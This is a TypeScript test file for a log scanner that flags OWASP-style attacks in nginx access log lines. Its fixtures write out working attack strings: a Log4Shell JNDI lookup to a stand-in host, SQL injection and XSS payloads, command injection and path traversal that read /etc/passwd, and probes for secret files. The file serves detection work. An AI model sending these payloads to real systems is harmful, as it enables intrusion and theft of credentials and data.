import { test } from "node:test";
import assert from "node:assert/strict";
import { OWASPScanner } from "../src/rules.js";

const nginx = (path: string, ua = "Mozilla/5.0") =>
    `203.0.113.7 - - [05/Dec/2026:10:00:00 +0000] "GET ${path} HTTP/1.1" 404 153 "-" "${ua}"`;

const categories = (line: string) => OWASPScanner.scan(line).map(m => m.category);
const hits = (line: string, fragment: string) => categories(line).some(c => c.includes(fragment));

test("clean requests produce no findings", () => {
    assert.deepEqual(OWASPScanner.scan(nginx("/")), []);
    assert.deepEqual(OWASPScanner.scan(nginx("/assets/app.css")), []);
    assert.deepEqual(OWASPScanner.scan(nginx("/blog/how-to-trade?page=2")), []);
    assert.deepEqual(OWASPScanner.scan(""), []);
});

test("detects Log4Shell JNDI lookups", () => {
    assert.ok(hits(nginx("/?x=${jndi:ldap://evil.example/a}"), "Log4Shell"));
});

test("detects SQL injection, URL-encoded too", () => {
    assert.ok(hits(nginx("/item?id=1' UNION SELECT username,password FROM users--"), "SQL"));
    assert.ok(hits(nginx("/item?id=1%27%20UNION%20SELECT%20null--"), "SQL"));
});

test("detects reflected XSS", () => {
    assert.ok(hits(nginx("/search?q=<script>alert(1)</script>"), "XSS"));
});

test("detects OS command injection", () => {
    assert.ok(hits(nginx("/ping?host=1.1.1.1;cat /etc/passwd"), "OS Command") || hits(nginx("/ping?host=1.1.1.1;cat /etc/passwd"), "Sensitive"));
});

test("detects template injection", () => {
    assert.ok(hits(nginx("/hello?name={{config.__class__}}"), "SSTI"));
});

test("malformed percent-encoding does not throw", () => {
    assert.doesNotThrow(() => OWASPScanner.scan(nginx("/a?b=%E0%A4%A' OR 1=1--")));
});

test("every match carries a risk, a summary and a tier", () => {
    for (const m of OWASPScanner.scan(nginx("/?x=${jndi:ldap://evil.example/a}"))) {
        assert.ok(["LOW", "MEDIUM", "HIGH", "CRITICAL"].includes(m.risk));
        assert.ok(m.summary.length > 0);
        assert.ok(m.tier);
    }
});

test("detects path traversal, plain and encoded", () => {
    assert.ok(hits(nginx("/../../../etc/passwd"), "Path Traversal"));
    assert.ok(hits(nginx("/static/..%2f..%2fetc%2fpasswd"), "Path Traversal"));
});

test("detects probes for secrets and admin entry points", () => {
    assert.ok(hits(nginx("/.env"), "Sensitive Files"));
    assert.ok(hits(nginx("/.git/config"), "Sensitive Files"));
    assert.ok(hits(nginx("/wp-login.php"), "WordPress"));
    assert.ok(hits(nginx("/xmlrpc.php"), "XMLRPC"));
});
